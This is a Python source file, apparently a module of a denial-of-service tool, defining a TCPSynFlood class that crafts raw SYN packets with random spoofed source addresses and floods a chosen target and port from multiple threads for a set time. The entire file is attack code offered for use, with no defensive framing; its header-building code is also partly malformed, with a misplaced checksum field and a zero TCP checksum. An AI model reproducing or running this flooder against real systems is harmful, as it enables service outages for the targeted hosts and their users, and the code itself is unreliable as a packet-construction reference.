# methods/tcp_syn.py
import socket
import struct
import random
import threading
import time

class TCPSynFlood:
    def __init__(self, target, port, duration, threads):
        self.target = target
        self.port = port
        self.duration = duration
        self.threads = threads
        self.running = False
        
    def create_packet(self, source_ip):
        packet = b''
        
        # IP Header
        packet += b'\x45\x00\x00\x28'  # Version, IHL, Type of Service | Total Length
        packet += struct.pack('!H', random.randint(1, 65535))  # Identification
        packet += b'\x40\x00\x40\x06'  # Flags, Fragment Offset | TTL, Protocol
        packet += struct.pack('!I', sum(struct.unpack('4B', socket.inet_aton(source_ip))))  # Header Checksum
        packet += socket.inet_aton(source_ip)  # Source IP
        packet += socket.inet_aton(self.target)  # Destination IP
        
        # TCP Header
        packet += struct.pack('!H', random.randint(1024, 65535))  # Source Port
        packet += struct.pack('!H', self.port)  # Destination Port
        packet += struct.pack('!I', random.randint(1, 4294967295))  # Sequence Number
        packet += struct.pack('!I', 0)  # Acknowledgment Number
        packet += b'\x50\x02\x00\x00'  # Data Offset, Reserved, Flags | Window Size
        packet += b'\x00\x00'  # Checksum
        packet += b'\x00\x00'  # Urgent Pointer
        
        return packet
    
    def flood(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
        sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        
        while self.running:
            source_ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
            packet = self.create_packet(source_ip)
            
            try:
                sock.sendto(packet, (self.target, 0))
            except:
                pass
    
    def start(self):
        self.running = True
        threads = []
        
        for _ in range(self.threads):
            t = threading.Thread(target=self.flood)
            t.daemon = True
            threads.append(t)
            t.start()
        
        time.sleep(self.duration)
        self.running = False